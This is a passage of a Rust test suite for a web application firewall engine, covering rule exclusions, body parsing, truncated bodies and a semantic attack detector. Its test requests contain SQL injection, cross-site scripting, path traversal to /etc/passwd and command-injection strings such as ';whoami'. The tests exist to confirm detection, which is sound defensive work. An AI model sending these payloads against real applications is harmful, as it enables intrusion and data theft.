    assert_eq!(decision.action, Action::Allow);
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["body-truncated"]);
    // An unknown format cut short is still only an unknown format.
    let mut plain = request.clone();
    plain
        .headers
        .retain(|(name, _)| !name.eq_ignore_ascii_case(b"content-type"));
    plain
        .headers
        .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
    assert_eq!(
        waf.inspect(&plain, &prefix).cause,
        Some(Cause::Rule { rule_id: 2 })
    );
    assert_eq!(
        waf.inspect(&request, &block()).cause,
        Some(Cause::TruncatedBody)
    );
}

#[test]
fn the_response_side_says_when_nothing_was_inspected() {
    use mxwaf_engine::Response;
    let waf = waf_with(
        "SecRuleEngine Off\nSecRule RESPONSE_STATUS \"@streq 500\" \"id:1,phase:3,deny,msg:'x'\"\n",
    );
    let (blocking, request) = (block(), get("/"));
    let answer = Response {
        status: 500,
        body_truncated: true,
        ..Response::default()
    };
    let (_, inspection) = waf.begin(&request, &blocking).request();
    let decision = inspection.response(&answer);
    assert_eq!(decision.action, Action::Allow);
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["rule-engine-off", "response-body-truncated"]);
}

#[test]
fn a_rule_can_have_an_unknown_body_read_as_a_form() {
    let rules = "SecRule REQBODY_PROCESSOR \"!@rx (?:URLENCODED|MULTIPART|XML|JSON)\" \
                 \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=URLENCODED\"\n\
                 SecRule ARGS \"@contains <script\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n";
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request
        .headers
        .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
    request.body = b"a=1&q=<script>".to_vec();
    let strict = Policy {
        mode: Mode::Block,
        unparsed_body: UnparsedBody::Block,
        malformed_body: ReadFailure::Block,
        ambiguous_content_type: ReadFailure::Block,
        raw_scan: RawScan::Off,
        ..Policy::default()
    };
    // Its fields exist for the rules, and it no longer counts as unparsed.
    let decision = waf_with(rules).inspect(&request, &strict);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 2 }));
    assert!(decision.signals.iter().all(|s| s.id != "body-not-parsed"));
    // It is still said that its real format was not parsed.
    assert!(decision.signals.iter().any(|s| s.id == "body-read-as-form"));
    request.body = b"a=1&q=hello".to_vec();
    assert_eq!(waf_with(rules).inspect(&request, &strict).cause, None);

    // Without the rule nothing changes.
    let plain = "SecRule ARGS \"@contains <script\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n";
    assert_eq!(
        waf_with(plain).inspect(&request, &strict).cause,
        Some(Cause::UnparsedBody)
    );

    // A body with a type of its own is read as that type, not as a form.
    let mut typed = json("{\"q\": \"<script>\"}");
    assert_eq!(
        waf_with(rules).inspect(&typed, &strict).cause,
        Some(Cause::Rule { rule_id: 2 })
    );
    typed.body = b"q=<script>".to_vec();
    assert_eq!(
        waf_with(rules).inspect(&typed, &strict).cause,
        Some(Cause::MalformedBody)
    );

    // An ambiguous declaration stays an error.
    request.headers.pop();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"text/plain, application/json".to_vec(),
    ));
    assert_eq!(
        waf_with(rules).inspect(&request, &strict).cause,
        Some(Cause::MalformedBody)
    );

    // The arguments read this way count towards the limit.
    request.headers.pop();
    request
        .headers
        .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
    request.body = b"a=1&b=2&c=3".to_vec();
    let few = Policy {
        max_arguments: 2,
        too_many_arguments: ReadFailure::Block,
        ..strict
    };
    assert_eq!(
        waf_with(rules).inspect(&request, &few).cause,
        Some(Cause::TooManyArguments)
    );
}

#[test]
fn uploaded_files_count_towards_the_argument_limit() {
    let mut body = String::new();
    for index in 0..5 {
        body.push_str(&format!(
            "--B\r\nContent-Disposition: form-data; name=\"f{index}\"; filename=\"a.txt\"\r\n\r\nx\r\n"
        ));
    }
    body.push_str("--B--\r\n");
    let mut request = get("/upload");
    request.method = b"POST".to_vec();
    request.headers.push((
        b"Content-Type".to_vec(),
        b"multipart/form-data; boundary=B".to_vec(),
    ));
    request.body = body.into_bytes();
    let policy = |max_arguments| Policy {
        max_arguments,
        ..block()
    };
    assert_eq!(waf().inspect(&request, &policy(5)).cause, None);
    assert_eq!(
        waf().inspect(&request, &policy(4)).cause,
        Some(Cause::TooManyArguments)
    );
}

#[test]
fn excluding_a_rule_others_depend_on_is_visible() {
    // The shape of an anomaly-scoring rule set: detect, add up, decide.
    let rules = "SecRule ARGS \"@contains evil\" \"id:10,phase:2,pass,t:none,msg:'x',setvar:tx.score=+5\"\n\
                 SecAction \"id:20,phase:2,pass,nolog,setvar:tx.total=+%{tx.score}\"\n\
                 SecRule TX:total \"@ge 5\" \"id:30,phase:2,deny,t:none,msg:'x'\"\n";
    let request = get("/?q=evil");
    assert_eq!(
        waf_with(rules).inspect(&request, &block()).cause,
        Some(Cause::Rule { rule_id: 30 })
    );
    let policy = Policy {
        excluded_rules: vec![(20, 20)],
        ..block()
    };
    let decision = waf_with(rules).inspect(&request, &policy);
    assert_eq!(decision.action, Action::Allow);
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["control-rule-excluded", "10"]);
    // Excluding a detection rule is an ordinary exclusion.
    let policy = Policy {
        excluded_rules: vec![(10, 10)],
        ..block()
    };
    assert!(waf_with(rules)
        .inspect(&request, &policy)
        .signals
        .is_empty());
}

#[test]
fn a_policy_variable_the_rule_files_overwrite_is_visible() {
    let rules = "SecAction \"id:1,phase:1,pass,nolog,setvar:tx.level=1\"\n\
                 SecRule &TX:other \"@eq 0\" \"id:2,phase:1,pass,nolog,setvar:tx.other=1\"\n\
                 SecRule TX:level \"@ge 2\" \"id:3,phase:2,deny,msg:'x'\"\n";
    let policy = Policy {
        variables: vec![
            ("Level".to_string(), b"2".to_vec()),
            ("other".to_string(), b"2".to_vec()),
        ],
        ..block()
    };
    let decision = waf_with(rules).inspect(&get("/"), &policy);
    // The policy asked for level 2 and got level 1; only `level` is fixed.
    assert_eq!(decision.action, Action::Allow);
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["policy-variable-overridden"]);
}

#[test]
fn the_inventory_tells_detection_from_control() {
    let rules = RuleSet::compile(
        &[SourceFile {
            name: "t.conf",
            text: "SecRule ARGS \"@contains evil\" \"id:10,phase:2,deny,t:none,tag:'attack-x',severity:'CRITICAL'\"\n\
                   SecAction \"id:20,phase:1,pass,nolog,setvar:tx.a=1\"\n\
                   SecRule TX:a \"@eq 1\" \"id:30,phase:2,pass,nolog,chain\"\n\
                   SecRule REQUEST_METHOD \"@streq GET\" \"setvar:tx.b=1\"\n\
                   SecRuleRemoveById 10\n",
        }],
        &[],
    )
    .expect("loads");
    let listed: Vec<(u64, u8, bool, bool, bool)> = rules
        .inventory()
        .iter()
        .map(|rule| (rule.id, rule.phase, rule.blocks, rule.control, rule.removed))
        .collect();
    assert_eq!(
        listed,
        [
            (10, 2, true, false, true),
            (20, 1, false, true, false),
            // One link reads the request, so this is not pure control.
            (30, 2, false, false, false),
        ]
    );
    assert_eq!(rules.inventory()[0].tags, ["attack-x"]);
    assert_eq!(rules.unconditional_variables(&[]), [("a".to_string(), 20)]);
    assert!(rules.unconditional_variables(&[(20, 20)]).is_empty());
}

fn scanning() -> Policy {
    Policy {
        mode: Mode::Block,
        semantic: Semantic::Off,
        ..Policy::default()
    }
}

fn posted(media: &[u8], body: &[u8]) -> Request {
    Request {
        method: b"POST".to_vec(),
        uri: b"/x".to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![
            (b"Host".to_vec(), b"example.com".to_vec()),
            (b"Content-Type".to_vec(), media.to_vec()),
        ],
        body: body.to_vec(),
        ..Request::default()
    }
}

#[test]
fn what_cannot_be_read_passes_and_its_bytes_are_scanned() {
    let waf = waf_with("");
    let attack = "1' union select 1,2,3-- -";
    let cases: Vec<(&[u8], String, &str)> = vec![
        (
            b"application/json",
            "{\"q\": \"PAYLOAD\", oops".into(),
            "body-malformed",
        ),
        (
            b"text/plain",
            "{\"q\": \"PAYLOAD\", oops".into(),
            "body-not-parsed",
        ),
        (
            b"application/xml",
            "<a><b>PAYLOAD</c></a>".into(),
            "body-malformed",
        ),
        (
            b"multipart/form-data; boundary=z",
            "--other\r\n\r\nPAYLOAD\r\n".into(),
            "body-malformed",
        ),
        (
            b"application/json, application/json",
            "{\"q\": \"PAYLOAD\"}".into(),
            "body-malformed",
        ),
        (
            b"application/x-ndjson",
            "{\"q\":\"PAYLOAD\"}\n{\"r\":1}\n".into(),
            "body-not-parsed",
        ),
    ];
    for (media, body, signal) in cases {
        let clean = waf.inspect(
            &posted(media, body.replace("PAYLOAD", "hello world").as_bytes()),
            &scanning(),
        );
        assert_eq!(clean.action, Action::Allow, "{body} {:?}", ids(&clean));
        assert!(ids(&clean).contains(&signal), "{body} {:?}", ids(&clean));
        let hit = waf.inspect(
            &posted(media, body.replace("PAYLOAD", attack).as_bytes()),
            &scanning(),
        );
        assert_eq!(
            hit.action,
            Action::Block { status: 403 },
            "{body} {:?}",
            ids(&hit)
        );
        assert!(
            ids(&hit).contains(&"semantic-sqli"),
            "{body} {:?}",
            ids(&hit)
        );
        // Off: recorded, and nothing looks at the bytes.
        let off = Policy {
            raw_scan: RawScan::Off,
            ..scanning()
        };
        assert_eq!(
            waf.inspect(
                &posted(media, body.replace("PAYLOAD", attack).as_bytes()),
                &off
            )
            .action,
            Action::Allow,
            "{body}"
        );
    }
}

#[test]
fn escapes_do_not_hide_an_attack_in_a_body_this_reader_refused() {
    let waf = waf_with("");
    let hit = waf.inspect(
        &posted(
            b"application/json",
            br#"{"id":"1'\tunion\tselect\t1,2,3-- -",}"#,
        ),
        &scanning(),
    );
    assert!(
        matches!(hit.cause, Some(Cause::Semantic { .. })),
        "{:?}",
        ids(&hit)
    );
    let hit = waf.inspect(
        &posted(
            b"application/json",
            br#"{"id":"\u003cscript\u003ealert(1)\u003c/script\u003e",}"#,
        ),
        &scanning(),
    );
    assert!(
        matches!(hit.cause, Some(Cause::Semantic { .. })),
        "{:?}",
        ids(&hit)
    );
}

#[test]
fn escaped_markup_is_scanned_as_text() {
    let waf = waf_with("");
    let hit = waf.inspect(
        &posted(
            b"application/xml",
            b"<a><b>&lt;script&gt;alert(1)&lt;/script&gt;</b>",
        ),
        &scanning(),
    );
    assert!(
        matches!(hit.cause, Some(Cause::Semantic { .. })),
        "{:?}",
        ids(&hit)
    );
    let hit = waf.inspect(
        &posted(b"application/xml", b"<a><b>../../../../etc/passwd</b>"),
        &scanning(),
    );
    assert!(
        matches!(hit.cause, Some(Cause::Semantic { .. })),
        "{:?}",
        ids(&hit)
    );
}

#[test]
fn each_read_failure_can_be_refused_on_its_own() {
    let waf = waf_with("");
    let malformed = posted(b"application/json", b"{oops");
    let ambiguous = posted(b"application/json, application/json", b"{}");
    let refuse = Policy {
        malformed_body: ReadFailure::Block,
        ..scanning()
    };
    assert_eq!(
        waf.inspect(&malformed, &refuse).cause,
        Some(Cause::MalformedBody)
    );
    assert_eq!(waf.inspect(&ambiguous, &refuse).action, Action::Allow);
    let refuse = Policy {
        ambiguous_content_type: ReadFailure::Block,
        ..scanning()
    };
    assert_eq!(
        waf.inspect(&ambiguous, &refuse).cause,
        Some(Cause::MalformedBody)
    );
    assert_eq!(waf.inspect(&malformed, &refuse).action, Action::Allow);
    let many: String = (0..20).map(|n| format!("a{n}=1&")).collect();
    let mut limited = Policy {
        max_arguments: 5,
        ..scanning()
    };
    let forms = posted(b"application/x-www-form-urlencoded", many.as_bytes());
    assert_eq!(waf.inspect(&forms, &limited).action, Action::Allow);
    limited.too_many_arguments = ReadFailure::Block;
    assert_eq!(
        waf.inspect(&forms, &limited).cause,
        Some(Cause::TooManyArguments)
    );
    // In the query too.
    assert!(matches!(
        waf.inspect(
            &get("/?a=1&b=2&c=3&d=4&e=5&f=6&q=1' union select 1,2,3-- -"),
            &Policy {
                too_many_arguments: ReadFailure::Scan,
                ..limited.clone()
            },
        )
        .cause,
        Some(Cause::Semantic { .. })
    ));
    // The arguments past the limit are still scanned as bytes.
    let beyond = format!("{many}z=1' union select 1,2,3-- -");
    limited.too_many_arguments = ReadFailure::Scan;
    assert!(matches!(
        waf.inspect(
            &posted(b"application/x-www-form-urlencoded", beyond.as_bytes()),
            &limited
        )
        .cause,
        Some(Cause::Semantic { .. })
    ));
}

#[test]
fn multipart_and_xml_cut_short_are_inspected_as_far_as_they_go() {
    let waf = waf_with(
        "SecRule ARGS \"@contains <script\" \"id:1,phase:2,deny,t:none,msg:'x'\"\n\
         SecRule FILES \"@contains .php\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n\
         SecRule XML:/* \"@contains <script\" \"id:3,phase:2,deny,t:none,msg:'x'\"\n",
    );
    let prefix = Policy {
        mode: Mode::Block,
        truncated_body: TruncatedBody::InspectPrefix,
        ..Policy::default()
    };
    let with = |media: &str, body: &str| {
        let mut request = json(body);
        request
            .headers
            .retain(|(name, _)| !name.eq_ignore_ascii_case(b"content-type"));
        request
            .headers
            .push((b"Content-Type".to_vec(), media.as_bytes().to_vec()));
        request.body_truncated = true;
        request
    };
    let form = "multipart/form-data; boundary=b";
    let field = "--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\n<script>\r\n--b\r\nContent-Disposition: form-data; name=\"r\"\r\n\r\nmore";
    assert_eq!(
        waf.inspect(&with(form, field), &prefix).cause,
        Some(Cause::Rule { rule_id: 1 })
    );
    let file = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.php\"\r\n\r\nAAAA";
    assert_eq!(
        waf.inspect(&with(form, file), &prefix).cause,
        Some(Cause::Rule { rule_id: 2 })
    );
    let clean =
        "--b\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nhello\r\n--b\r\nContent-Dispos";
    let decision = waf.inspect(&with(form, clean), &prefix);
    assert_eq!(decision.action, Action::Allow, "{:?}", decision.signals);
    let xml = "<a><b>&lt;script</b><c>tail &am";
    assert_eq!(
        waf.inspect(&with("application/xml", xml), &prefix).cause,
        Some(Cause::Rule { rule_id: 3 })
    );
    for clean in [
        "<a><b>x</b><c attr=\"unfin",
        "<a><![CDATA[ some",
        "<a><!-- some",
        "<a>text",
    ] {
        let decision = waf.inspect(&with("application/xml", clean), &prefix);
        assert_eq!(
            decision.action,
            Action::Allow,
            "{clean} {:?}",
            decision.signals
        );
        assert!(
            !decision.signals.iter().any(|s| s.id == "body-malformed"),
            "{clean}"
        );
    }
    // What is wrong in the part that is there is still reported.
    let bad = waf.inspect(
        &with(
            "application/json",
            "{\"a\": nope, \"pad\": \"AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA",
        ),
        &prefix,
    );
    assert!(bad.signals.iter().any(|s| s.id == "body-malformed"));
}

#[test]
fn an_empty_structured_body_cut_short_is_not_a_clean_one() {
    let mut request = json("");
    request.body_truncated = true;
    let prefix = Policy {
        truncated_body: TruncatedBody::InspectPrefix,
        ..block()
    };
    let decision = waf().inspect(&request, &prefix);
    assert_eq!(decision.action, Action::Allow);
    assert!(decision.signals.iter().any(|s| s.id == "body-truncated"));
}

#[test]
fn a_body_read_as_form_in_the_header_phase_is_seen_whole_in_the_body_phase() {
    // A rule in the header phase reads ARGS before the body is read as a
    // form; the body phase must not get what it saw then.
    let rules = "SecRule REQBODY_PROCESSOR \"!@rx (?:URLENCODED|MULTIPART|XML|JSON)\" \
                 \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=URLENCODED\"\n\
                 SecRule ARGS \"@rx nothing\" \"id:2,phase:1,pass,nolog\"\n\
                 SecRule ARGS_COMBINED_SIZE \"@gt 1000000\" \"id:3,phase:1,pass,nolog\"\n\
                 SecRule REQBODY_PROCESSOR \"@streq URLENCODED\" \"id:11,phase:2,pass,msg:'y'\"\n\
                 SecRule ARGS \"@contains attack\" \"id:10,phase:2,deny,t:none,msg:'x'\"\n";
    let mut request = get("/");
    request.method = b"POST".to_vec();
    request
        .headers
        .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
    request.body = b"q=attack".to_vec();
    let blocking = Policy {
        mode: Mode::Block,
        unparsed_body: UnparsedBody::Block,
        ..Policy::default()
    };
    let decision = waf_with(rules).inspect(&request, &blocking);
    assert_eq!(decision.cause, Some(Cause::Rule { rule_id: 10 }));
    let ids: Vec<&str> = decision.signals.iter().map(|s| s.id.as_str()).collect();
    assert!(ids.contains(&"11"), "{ids:?}");
}

#[test]
fn a_rule_cannot_turn_observing_into_blocking() {
    let waf = waf_with(
        "SecAction \"id:1,phase:1,pass,nolog,ctl:ruleEngine=On\"\n\
         SecRule ARGS \"@contains evil\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n\
         SecRule ARGS \"@contains evil\" \"id:3,phase:2,deny,t:none,msg:'y'\"\n",
    );
    let request = get("/?q=evil");
    // Observing: nothing is blocked, and the record is complete: the rule
    // after the first denial still ran.
    let observed = waf.inspect(&request, &Policy::default());
    assert_eq!(observed.action, Action::Allow);
    assert_eq!(observed.verdict, Action::Block { status: 403 });
    let ids: Vec<&str> = observed.signals.iter().map(|s| s.id.as_str()).collect();
    assert_eq!(ids, ["2", "3"]);
    // Rule files that ask for detection only hold it back the same way.
    let held = waf_with(
        "SecRuleEngine DetectionOnly\n\
         SecAction \"id:1,phase:1,pass,nolog,ctl:ruleEngine=On\"\n\
         SecRule ARGS \"@contains evil\" \"id:2,phase:2,deny,t:none,msg:'x'\"\n",
    );
    assert_eq!(held.inspect(&request, &block()).action, Action::Allow);
}

#[test]
fn the_semantic_layer_records_by_default_and_blocks_when_asked() {
    // No rules at all: whatever is found is the semantic layer's.
    let waf = waf_with("SecRuleEngine On\n");
    let attack = get("/?file=..%2F..%2F..%2Fetc%2Fpasswd&host=1%3Bwhoami");
    let recording = Policy {
        mode: Mode::Block,
        ..Policy::default()
    };
    let decision = waf.inspect(&attack, &recording);
    assert_eq!(decision.action, Action::Allow);
    let found: Vec<(&str, &str)> = decision
        .signals
        .iter()
        .map(|s| (s.id.as_str(), s.location.as_str()))
        .collect();
    assert_eq!(
        found,
        [
            ("semantic-path-traversal", "ARGS_GET:file"),
            ("semantic-command-injection", "ARGS_GET:host"),
        ]
    );
    assert!(decision
        .signals
        .iter()
        .all(|s| s.layer == Layer::Semantic && s.confidence.is_some()));

    let blocking = Policy {
        semantic: Semantic::Block,
        ..recording.clone()
    };
    let decision = waf.inspect(&attack, &blocking);
    assert_eq!(decision.action, Action::Block { status: 403 });
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::PathTraversal
        })
    );

    // Something it is only half sure of does not block on its own.
    let unsure = get("/?img=..%2Flogo.png");
    let decision = waf.inspect(&unsure, &blocking);
    assert_eq!(decision.action, Action::Allow);
    assert_eq!(
        decision.signals[0].confidence,
        Some(mxwaf_engine::Confidence::Medium)
    );

    let off = Policy {
        semantic: Semantic::Off,
        ..recording
    };
    assert!(waf.inspect(&attack, &off).signals.is_empty());
}

fn semantic_block() -> Policy {
    Policy {
        mode: Mode::Block,
        semantic: Semantic::Block,
        truncated_body: TruncatedBody::Block,
        ..Policy::default()
    }
}

fn ids(decision: &mxwaf_engine::Decision) -> Vec<&str> {
    decision.signals.iter().map(|s| s.id.as_str()).collect()
}

#[test]
fn the_semantic_layer_does_not_block_what_the_rules_were_told_to_let_through() {
    let attack = "/health?q=1%27%20OR%20%271%27%3D%271";
    for (control, why) in [
        ("allow", "A rule allowed this request"),
        ("ctl:ruleEngine=Off", "A rule switched the rule engine off"),
        (
            "ctl:ruleEngine=DetectionOnly",
            "A rule switched this request to detection only",
        ),
    ] {
        let waf = waf_with(&format!(
            "SecRule REQUEST_FILENAME \"@streq /health\" \"id:1,phase:1,pass,nolog,{control}\"\n"
        ));
        let decision = waf.inspect(&get(attack), &semantic_block());
        assert_eq!(decision.action, Action::Allow, "{control}");
        // Still recorded, and why it did not block is said.
        assert!(ids(&decision).contains(&"semantic-sqli"), "{control}");
        let held = decision
            .signals
            .iter()
            .find(|s| s.id == "semantic-held-back")
            .unwrap_or_else(|| panic!("{control}: {:?}", ids(&decision)));
        assert!(
            String::from_utf8_lossy(&held.message).starts_with(why),
            "{control}"
        );
    }
    // Without the control it blocks.
    let waf =
        waf_with("SecRule REQUEST_FILENAME \"@streq /other\" \"id:1,phase:1,pass,nolog,allow\"\n");
    let decision = waf.inspect(&get(attack), &semantic_block());
    assert_eq!(
        decision.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::Sqli
        })
    );
}

#[test]
fn a_value_removed_from_the_rules_for_an_attack_is_removed_for_the_semantic_layer() {
    let rules = "SecRule REQUEST_FILENAME \"@streq /search\" \
                 \"id:1,phase:1,pass,nolog,ctl:ruleRemoveTargetById=942100;ARGS:q\"\n\
                 SecRule ARGS \"@rx ^never$\" \"id:942100,phase:2,deny,tag:'attack-sqli'\"\n\
                 SecRule ARGS \"@rx ^never$\" \"id:932100,phase:2,deny,tag:'attack-rce'\"\n";
    let waf = waf_with(rules);
    // The SQL injection rules leave `q` alone; so does the semantic layer.
    let decision = waf.inspect(
        &get("/search?q=1%27%20OR%20%271%27%3D%271"),
        &semantic_block(),
    );
    assert_eq!(decision.action, Action::Allow, "{:?}", ids(&decision));
    assert!(ids(&decision).contains(&"semantic-held-back"));
    // Another argument, or another kind of attack in `q`, still blocks.
    let other = waf.inspect(
        &get("/search?r=1%27%20OR%20%271%27%3D%271"),
        &semantic_block(),
    );
    assert_eq!(other.action, Action::Block { status: 403 });
    let command = waf.inspect(&get("/search?q=127.0.0.1%3Bwhoami"), &semantic_block());
    assert_eq!(
        command.cause,
        Some(Cause::Semantic {
            kind: mxwaf_engine::Kind::CommandInjection
        })
    );
    // A route that excludes the rules for an attack excludes it here too.
    let excluded = Policy {
        excluded_rules: vec![(942100, 942100)],
        ..semantic_block()
    };
    let decision = waf.inspect(&get("/x?r=1%27%20OR%20%271%27%3D%271"), &excluded);
    assert_eq!(decision.action, Action::Allow);
    let held = decision
        .signals
        .iter()
        .find(|s| s.id == "semantic-held-back")
        .expect("said why");
    assert!(String::from_utf8_lossy(&held.message).starts_with("The rules for sqli were removed"));
}

fn exclusion(first: u64, last: u64, collection: &str, name: &str) -> TargetExclusion {
    TargetExclusion {
        first,
        last,
        collection: collection.to_string(),
        name: name.to_string(),
    }
}

#[test]
fn a_policy_takes_one_value_away_from_one_rule() {
    let leaving_q = Policy {
        excluded_targets: vec![exclusion(10, 10, "ARGS", "q")],
        ..block()
    };
    // Rule 10 no longer sees `q`, in any case of the name...
    for uri in ["/?q=<script>", "/?Q=<script>"] {
        let decision = waf().inspect(&get(uri), &leaving_q);
        assert_eq!(decision.action, Action::Allow, "{uri}");
        assert!(decision.signals.is_empty(), "{uri}: {:?}", ids(&decision));
    }
    // ...but still sees every other argument, and other routes see `q`.
    let other = waf().inspect(&get("/?q=hello&r=<script>"), &leaving_q);
    assert_eq!(other.cause, Some(Cause::Rule { rule_id: 99 }));
    assert_eq!(
        waf().inspect(&get("/?q=<script>"), &block()).cause,
        Some(Cause::Rule { rule_id: 99 })
    );
    // A range outside rule 10 leaves it alone.
    let elsewhere = Policy {
        excluded_targets: vec![exclusion(11, 98, "ARGS", "q")],
        ..block()
    };
    assert_eq!(
        waf().inspect(&get("/?q=<script>"), &elsewhere).cause,
        Some(Cause::Rule { rule_id: 99 })
    );
    // Other collections than the one named are still inspected: a header of
    // the same name is not the argument.
    let header = Policy {
        excluded_targets: vec![exclusion(11, 11, "REQUEST_HEADERS", "X-Other")],
        ..block()
    };
    let mut scanner = get("/");
    scanner
        .headers
        .push((b"User-Agent".to_vec(), b"nikto".to_vec()));
    assert_eq!(ids(&waf().inspect(&scanner, &header)), ["11"]);
    let agent = Policy {
        excluded_targets: vec![exclusion(11, 11, "REQUEST_HEADERS", "user-agent")],
        ..block()
    };
    assert!(waf().inspect(&scanner, &agent).signals.is_empty());
}

#[test]
fn cookies_and_names_are_excluded_by_name() {
    let waf = waf_with(
        "SecRule REQUEST_COOKIES|REQUEST_COOKIES_NAMES|ARGS_NAMES \"@contains evil\" \"id:20,phase:2,deny,status:403\"\n",
    );
    let mut cookie = get("/");
    cookie
        .headers
        .push((b"Cookie".to_vec(), b"session=evil; other=fine".to_vec()));
    let mut cookie_name = get("/");
    cookie_name
        .headers
        .push((b"Cookie".to_vec(), b"evil=1".to_vec()));
    let name = get("/?evil=1");
    for (request, collection, member) in [
        (&cookie, "REQUEST_COOKIES", "session"),
        (&cookie_name, "REQUEST_COOKIES_NAMES", "evil"),
        (&name, "ARGS_NAMES", "evil"),
    ] {
        assert_eq!(
            waf.inspect(request, &block()).cause,
            Some(Cause::Rule { rule_id: 20 }),
            "{collection}"
        );
        let policy = Policy {
            excluded_targets: vec![exclusion(20, 20, collection, member)],
            ..block()
        };
        assert_eq!(
            waf.inspect(request, &policy).action,
            Action::Allow,
            "{collection}"
        );
        // Naming another member leaves this one inspected.
        let policy = Policy {
            excluded_targets: vec![exclusion(20, 20, collection, "unrelated")],
            ..block()
        };
        assert_eq!(
            waf.inspect(request, &policy).cause,
            Some(Cause::Rule { rule_id: 20 }),
            "{collection}"
        );
    }
}

#[test]
fn an_exclusion_holds_for_the_collection_it_names() {
    let waf = waf_with("SecRule ARGS_GET \"@contains evil\" \"id:30,phase:2,deny,status:403\"\n");
    let policy = Policy {
        excluded_targets: vec![exclusion(30, 30, "ARGS", "q")],
        ..block()
    };
    // The rule reads ARGS_GET; leaving out ARGS:q does not reach it.
    assert_eq!(
        waf.inspect(&get("/?q=evil"), &policy).cause,
        Some(Cause::Rule { rule_id: 30 })
    );
}

#[test]
fn a_target_exclusion_the_engine_cannot_apply_refuses_the_request() {
    for (bad, why) in [
        (exclusion(10, 10, "ARGS", ""), "names no member"),
        (exclusion(10, 10, "TX", "score"), "cannot be excluded"),
        (exclusion(10, 10, "args", "q"), "cannot be excluded"),
        (exclusion(10, 10, "REQUEST_BODY", "q"), "cannot be excluded"),
        (exclusion(12, 10, "ARGS", "q"), "is reversed"),
        (exclusion(10, 10, "ARGS", "/^q/"), "not one exact name"),
        (exclusion(10, 10, "ARGS", "q #x"), "not one exact name"),
        (exclusion(10, 10, "ARGS", "Json"), "whole JSON body"),
        (exclusion(10, 10, "ARGS", "q\"x"), "not one exact name"),
        (exclusion(10, 10, "ARGS", "caf\u{e9}"), "not one exact name"),
        (
            exclusion(10, 10, "ARGS", &"q".repeat(252)),
            "longer than 256",
        ),
    ] {
        let policy = Policy {
            excluded_targets: vec![bad.clone()],
            ..block()
        };
        let decision = waf().inspect(&get("/?q=<script>"), &policy);
        assert_eq!(decision.cause, Some(Cause::InvalidPolicy), "{bad:?}");
        let message = String::from_utf8_lossy(&decision.signals[0].message).into_owned();
        assert!(message.contains(why), "{bad:?}: {message}");
        // Observed, nothing is left out on a guess: the rule still matches.
        let observed = Policy {
            mode: Mode::Observe,
            ..policy
        };
        assert!(
            ids(&waf().inspect(&get("/?q=<script>"), &observed)).contains(&"10"),
            "{bad:?}"
        );
    }
}

#[test]
fn a_policy_holds_at_most_so_many_target_exclusions() {
    let many = |count: usize| Policy {
        excluded_targets: (0..count)
            .map(|i| exclusion(10, 10, "ARGS", &format!("p{i}")))
            .collect(),
        ..block()
    };
    let at_most = many(mxwaf_engine::MAX_TARGET_EXCLUSIONS);
    assert_eq!(
        waf()
            .inspect(&get("/?p3=<script>&q=<script>"), &at_most)
            .cause,
        Some(Cause::Rule { rule_id: 99 })
    );
    let decision = waf().inspect(
        &get("/?q=hello"),
        &many(mxwaf_engine::MAX_TARGET_EXCLUSIONS + 1),
    );
    assert_eq!(decision.cause, Some(Cause::InvalidPolicy));
}

#[test]
fn the_index_finds_each_exclusion_by_name_and_rule() {
    // Many exclusions on many rules: each still holds for its own rule and
    // name only, in any case of the name.
    let waf = waf_with(
        "SecRule ARGS \"@contains evil\" \"id:40,phase:2,deny,status:403\"\n\
         SecRule ARGS \"@contains evil\" \"id:41,phase:2,deny,status:403\"\n",
    );
    let mut excluded: Vec<TargetExclusion> = (0..500)
        .map(|i| exclusion(41, 41, "ARGS", &format!("n{i}")))
        .collect();
    excluded.push(exclusion(40, 40, "ARGS", "Target"));
    excluded.push(exclusion(41, 41, "ARGS", "target"));
    excluded.push(exclusion(40, 41, "ARGS_NAMES", "evil"));
    let policy = Policy {
        excluded_targets: excluded,
        ..block()
    };
    assert_eq!(
        waf.inspect(&get("/?TARGET=evil"), &policy).action,
        Action::Allow
    );
    assert_eq!(waf.inspect(&get("/?evil=1"), &policy).action, Action::Allow);
    // n7 is left out of 41 only; 40 still sees it.
    assert_eq!(
        waf.inspect(&get("/?n7=evil"), &policy).cause,
        Some(Cause::Rule { rule_id: 40 })
    );
    assert_eq!(
        waf.inspect(&get("/?other=evil"), &policy).cause,
        Some(Cause::Rule { rule_id: 40 })
    );
}

#[test]
fn taking_a_value_away_from_a_rule_that_blocks_or_steers_is_visible() {
    let policy = Policy {
        excluded_targets: vec![exclusion(90, 100, "ARGS", "q")],
        ..block()
    };
    let decision = waf().inspect(&get("/?r=hello"), &policy);
    assert_eq!(ids(&decision), ["steering-rule-target-excluded"]);
    assert!(String::from_utf8_lossy(&decision.signals[0].message).ends_with(": 99"));
    // A rule that changes how the body is read, on a header.
    let steering = waf_with(
        "SecRule REQUEST_HEADERS:Content-Type \"@rx ^text/plain\" \"id:1,phase:1,pass,nolog,ctl:requestBodyProcessor=URLENCODED\"\n",
    );
    let policy = Policy {
        excluded_targets: vec![exclusion(1, 1, "REQUEST_HEADERS", "Content-Type")],
        ..block()
    };
